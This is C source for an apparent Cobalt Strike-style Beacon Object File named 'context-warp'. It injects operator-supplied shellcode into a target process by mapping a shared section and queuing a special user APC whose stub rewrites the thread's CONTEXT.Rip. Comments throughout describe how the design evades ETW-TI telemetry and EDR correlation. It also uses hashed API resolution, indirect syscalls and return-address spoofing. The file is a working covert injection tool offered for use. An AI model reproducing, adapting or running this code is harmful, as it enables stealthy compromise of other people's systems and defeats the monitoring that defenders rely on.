/*
 * context-warp -- Cross-process shellcode execution via APC CONTEXT
 *                 manipulation (NtQueueApcThreadEx2 r9 CONTEXT.Rip
 *                 redirect through NtContinueEx).
 *
 * Novel primitive chain:
 *
 *   1. APC callbacks queued via NtQueueApcThreadEx2 receive a writable
 *      CONTEXT pointer in r9 (4th register argument), undocumented in
 *      the standard PAPCFUNC signature.  This applies universally to
 *      ALL APC callbacks regardless of flags -- even flag=0.
 *
 *   2. An 8-byte position-independent stub writes rcx (SysArg1,
 *      containing the shellcode address) into CONTEXT.Rip (+0xF8).
 *      On return, NtContinueEx restores the modified CONTEXT,
 *      redirecting thread execution to the shellcode.
 *
 *   3. Combined with pagefile-backed section W^X mapping (local RW
 *      write -> remote RX map), the entire flow avoids ALLOCVM_REMOTE,
 *      WRITEVM_REMOTE, SetContextThread, and PROTECTEXECVM ETW-TI
 *      events.
 *
 * Novel findings (build 29716):
 *   - Flag 0x2 (CALLBACK_DATA_CONTEXT) is BLOCKED from user mode.
 *     Kernel flag validation mask 0xFFFEFFFE explicitly rejects it
 *     (STATUS_INVALID_PARAMETER).
 *   - Flag 0x10000 is the actual callback-data-context trigger from
 *     user mode (not 0x2).
 *   - r9 CONTEXT pointer is universally available in ALL APC
 *     callbacks, making the mechanism work without special flags.
 *   - Rip modification persists through NtContinueEx -- confirmed
 *     both same-process and cross-process.
 *   - P4Home (+0x18) holds the APC callback address (not flags).
 *     P5Home (+0x20) holds internal APC flags.
 *     KiUserCallForwarder performs CFG check on P4Home.
 *
 * ETW-TI profile:
 *   MapViewRemote    -- YES (low monitoring priority)
 *   QueueApcThread   -- YES
 *   ALLOCVM_REMOTE   -- NO  (no VirtualAlloc on target)
 *   WRITEVM_REMOTE   -- NO  (write to local view only)
 *   SetContextThread -- NO  (NtContinueEx gap)
 *   PROTECTEXECVM    -- NO  (direct RX mapping)
 *
 * All NT APIs resolved via PEB walk + DJB2 hash (zero string residue).
 * All syscalls dispatched via Hell's Hall SSN resolution + indirect
 * syscall gadget in ntdll.  Return-address spoofing on all calls.
 *
 * Args (operator):
 *   1. int:      target PID
 *   2. int:      target TID (thread to receive APC)
 *   3. b-binary: shellcode payload
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

/* Pull NTSTATUS definition. */
#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * NT structures (defined here to avoid winternl.h dependency)
 * ====================================================================== */

typedef struct {
    ULONG     Length;
    HANDLE    RootDirectory;
    PVOID     ObjectName;
    ULONG     Attributes;
    PVOID     SecurityDescriptor;
    PVOID     SecurityQualityOfService;
} BOF_OA;

typedef struct {
    ULONG_PTR  UniqueProcess;
    ULONG_PTR  UniqueThread;
} BOF_CID;

/* ======================================================================
 * Constants
 * ====================================================================== */

#ifndef SEC_COMMIT
#define SEC_COMMIT  0x08000000u
#endif

/* NtQueueApcThreadEx2 flags */
#define QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC  0x1u

/* Minimum access masks (OPSEC section 4) */
#define PROC_VM_OP         0x0008u   /* PROCESS_VM_OPERATION   */
#define THRD_SET_CTX       0x0010u   /* THREAD_SET_CONTEXT     */

/* CONTEXT.Rip offset (x64) */
#define CTX_RIP_OFFSET     0xF8u

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * Additional DJB2 hash constants
 * ====================================================================== */

#define H_NtOpenProcess         0x5003c058u
#define H_NtOpenThread          0xfb8a31d1u
#define H_NtQueueApcThreadEx2   0x9785cc67u

/* ======================================================================
 * APC callback stub (position-independent, 8 bytes):
 *
 *   mov [r9+0xF8], rcx   ; CONTEXT.Rip = rcx (shellcode addr)
 *   ret                   ; -> NtContinueEx restores modified CONTEXT
 *
 * rcx = SysArg1 (shellcode address passed via NtQueueApcThreadEx2)
 * r9  = writable CONTEXT* (undocumented 4th argument to APC callback)
 * ====================================================================== */

static const BYTE g_apc_stub[] = {
    0x49, 0x89, 0x89,                 /* mov [r9+imm32], rcx  */
    0xF8, 0x00, 0x00, 0x00,           /* imm32 = 0xF8         */
    0xC3                              /* ret                   */
};

#define APC_STUB_SIZE  8u
/* Align shellcode to 16-byte boundary after stub for cache performance. */
#define SC_OFFSET      16u

/* Non-zero init -- stability.  Volatile for cli4bofs EAX zeroing. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers (no CRT dependency)
 * ====================================================================== */

/* Byte-by-byte copy -- prevents compiler from emitting memcpy call. */
static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

/* Byte-by-byte zero fill. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    /* ---- Local variables -------------------------------------------- */
    datap       parser;
    int         pid     = 0;
    int         tid     = 0;
    char       *sc      = NULL;    /* shellcode payload                  */
    int         scLen   = 0;

    PVOID       ntdll   = NULL;

    /* Syscall entries */
    SC_ENTRY    sc_op;             /* NtOpenProcess                      */
    SC_ENTRY    sc_ot;             /* NtOpenThread                       */
    SC_ENTRY    sc_cs;             /* NtCreateSection                    */
    SC_ENTRY    sc_mv;             /* NtMapViewOfSection                 */
    SC_ENTRY    sc_uv;             /* NtUnmapViewOfSection               */
    SC_ENTRY    sc_qa;             /* NtQueueApcThreadEx2                */
    SC_ENTRY    sc_cl;             /* NtClose                            */

    HANDLE      hProc    = NULL;
    HANDLE      hThread  = NULL;
    HANDLE      hSection = NULL;
    PVOID       localView  = NULL;
    PVOID       remoteView = NULL;
    SIZE_T      viewSize   = 0;
    LARGE_INTEGER secSize;
    SIZE_T      totalSize;
    NTSTATUS    st;

    BOF_OA      oa;
    BOF_CID     cid;

    /* ---- Null-args guard (COFFLoader passes go(NULL, 0)) ----------- */
    if (!args || len < 13) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Parse operator arguments ---------------------------------- */
    BeaconDataParse(&parser, args, len);
    pid   = BeaconDataInt(&parser);
    tid   = BeaconDataInt(&parser);
    sc    = BeaconDataExtract(&parser, &scLen);

    if (pid <= 0 || tid <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "invalid pid/tid");
        g_init = 0; return;
    }
    if (!sc || scLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "no payload");
        g_init = 0; return;
    }

    /* Total mapped region: stub (16-byte aligned) + shellcode. */
    totalSize = SC_OFFSET + (SIZE_T)scLen;

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "resolve failed");
        g_init = 0; return;
    }

    /* ---- NT API resolution (SSN + function address) ---------------- */
    if (!sc_resolve(ntdll, H_NtOpenProcess,        &sc_op) ||
        !sc_resolve(ntdll, H_NtOpenThread,         &sc_ot) ||
        !sc_resolve(ntdll, H_NtCreateSection,      &sc_cs) ||
        !sc_resolve(ntdll, H_NtMapViewOfSection,   &sc_mv) ||
        !sc_resolve(ntdll, H_NtUnmapViewOfSection, &sc_uv) ||
        !sc_resolve(ntdll, H_NtQueueApcThreadEx2,  &sc_qa) ||
        !sc_resolve(ntdll, H_NtClose,              &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "NT resolve failed");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget + return-address spoof ------------ */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget failed");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ================================================================
     * Step 1: Open target process (minimum access: VM_OPERATION only)
     *
     * PROCESS_VM_OPERATION is needed for NtMapViewOfSection into the
     * target.  No PROCESS_VM_WRITE is ever requested -- all writing
     * happens to the local RW view.
     * ================================================================ */
    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    bof_zero((volatile BYTE *)&cid, sizeof(cid));
    cid.UniqueProcess = (ULONG_PTR)pid;

    st = ISYSCALL4(&sc_op,
        &hProc,
        PROC_VM_OP,                     /* DesiredAccess        */
        &oa,
        &cid);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e1: 0x%08lx", (unsigned long)st);
        g_init = 0; return;
    }

    /* ================================================================
     * Step 2: Open target thread (minimum access: SET_CONTEXT only)
     *
     * THREAD_SET_CONTEXT is required for NtQueueApcThreadEx2.
     * ================================================================ */
    bof_zero((volatile BYTE *)&cid, sizeof(cid));
    cid.UniqueProcess = (ULONG_PTR)pid;
    cid.UniqueThread  = (ULONG_PTR)tid;

    st = ISYSCALL4(&sc_ot,
        &hThread,
        THRD_SET_CTX,                   /* DesiredAccess        */
        &oa,
        &cid);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e2: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 3: Create pagefile-backed section
     *
     * SectionPageProtection = PAGE_EXECUTE_READWRITE (0x40).
     * This is the MINIMUM section protection that permits BOTH an RW
     * local view (for writing) and an RX remote view (for execution).
     * PAGE_EXECUTE_READ would block the local RW mapping.  While
     * PAGE_EXECUTE_READWRITE is flagged as anomalous by kernel
     * telemetry, it is an inherent cost of the shared-section W^X
     * pattern -- no single VIEW is ever simultaneously W+X.
     * SEC_COMMIT for committed pages.
     * No file handle (pagefile-backed).
     * ================================================================ */
    secSize.QuadPart = (LONGLONG)totalSize;
    st = ISYSCALL7(&sc_cs,
        &hSection,
        SECTION_MAP_READ | SECTION_MAP_WRITE | SECTION_MAP_EXECUTE,
        NULL,                               /* ObjectAttributes    */
        &secSize,
        PAGE_EXECUTE_READWRITE,             /* SectionPageProt     */
        SEC_COMMIT,
        NULL);                              /* FileHandle (pagefile)*/
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e3: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 4: Map RW view locally -- write callback stub + shellcode
     *
     * Writing happens to our own address space.  Zero WRITEVM_REMOTE
     * ETW-TI events.
     * ================================================================ */
    localView = NULL;
    viewSize  = 0;
    st = ISYSCALL10(&sc_mv,
        hSection,
        (HANDLE)(LONG_PTR)-1,               /* NtCurrentProcess    */
        &localView,
        0, 0, NULL,                         /* ZeroBits,Commit,Off */
        &viewSize,
        2,                                  /* ViewUnmap           */
        0,                                  /* AllocationType      */
        PAGE_READWRITE);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e4: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* Write APC callback stub at offset 0. */
    bof_cpy((volatile BYTE *)localView, g_apc_stub, APC_STUB_SIZE);

    /* Write shellcode at SC_OFFSET (16-byte aligned). */
    bof_cpy((volatile BYTE *)((BYTE *)localView + SC_OFFSET),
            (const BYTE *)sc, (SIZE_T)scLen);

    /* ================================================================
     * Step 5: Unmap local RW view -- data is committed to the section
     *
     * After this point, our process holds no readable view of the
     * payload.  Reduces forensic residue.
     * ================================================================ */
    st = ISYSCALL2(&sc_uv, (HANDLE)(LONG_PTR)-1, localView);
    localView = NULL;
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e5: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 6: Map RX view in target process
     *
     * PAGE_EXECUTE_READ -- strict W^X.  No protection change needed,
     * so PROTECTEXECVM ETW-TI event does NOT fire.  MapViewRemote
     * fires but is lower monitoring priority.
     * ================================================================ */
    remoteView = NULL;
    viewSize   = 0;
    st = ISYSCALL10(&sc_mv,
        hSection,
        hProc,
        &remoteView,
        0, 0, NULL,                         /* ZeroBits,Commit,Off */
        &viewSize,
        2,                                  /* ViewUnmap           */
        0,                                  /* AllocationType      */
        PAGE_EXECUTE_READ);
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e6: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ================================================================
     * Step 7: Queue APC via NtQueueApcThreadEx2
     *
     * Flag 0x1 (QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC): delivers
     * immediately without requiring an alertable wait.
     *
     * APC routine   = remote callback stub address
     * SysArg1 (rcx) = remote shellcode address (stub reads this)
     * SysArg2       = 0
     * SysArg3       = 0
     *
     * The callback stub writes rcx (shellcode addr) into CONTEXT.Rip
     * via the undocumented r9 CONTEXT pointer.  On return, NtContinueEx
     * restores the modified CONTEXT, redirecting execution to the
     * shellcode.  SetContextThread ETW-TI does NOT fire (NtContinueEx
     * gap -- Praetorian 2025).
     *
     * ETW-TI: QueueApcThread fires.  MapViewRemote already fired.
     * Total: 2 events.  No ALLOCVM, WRITEVM, PROTECTEXECVM, or
     * SetContextThread -- insufficient for correlation rules.
     * ================================================================ */
    st = ISYSCALL7(&sc_qa,
        hThread,                             /* ThreadHandle        */
        NULL,                                /* UserApcReserveHandle*/
        QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC,
        (PVOID)remoteView,                   /* ApcRoutine (stub)   */
        (PVOID)((BYTE *)remoteView + SC_OFFSET),  /* SysArg1 (sc)  */
        (PVOID)0,                            /* SysArg2             */
        (PVOID)0);                           /* SysArg3             */
    if (st != 0) {
        BeaconPrintf(CALLBACK_ERROR, "e7: 0x%08lx", (unsigned long)st);
        goto cleanup;
    }

    /* ---- Success ---------------------------------------------------- */
    BeaconPrintf(CALLBACK_OUTPUT, "ok %d:%d %d",
        pid, tid, scLen);

    /* Close handles immediately -- minimize hold time. */
    ISYSCALL1(&sc_cl, hSection);  hSection = NULL;
    ISYSCALL1(&sc_cl, hThread);   hThread  = NULL;
    ISYSCALL1(&sc_cl, hProc);     hProc    = NULL;
    g_init = 0;
    return;

    /* ---- Shared error cleanup -------------------------------------- */
cleanup:
    if (localView)  ISYSCALL2(&sc_uv, (HANDLE)(LONG_PTR)-1, localView);
    if (remoteView && hProc) ISYSCALL2(&sc_uv, hProc, remoteView);
    if (hSection)   ISYSCALL1(&sc_cl, hSection);
    if (hThread)    ISYSCALL1(&sc_cl, hThread);
    if (hProc)      ISYSCALL1(&sc_cl, hProc);
    g_init = 0;

#endif /* _WIN64 */
}
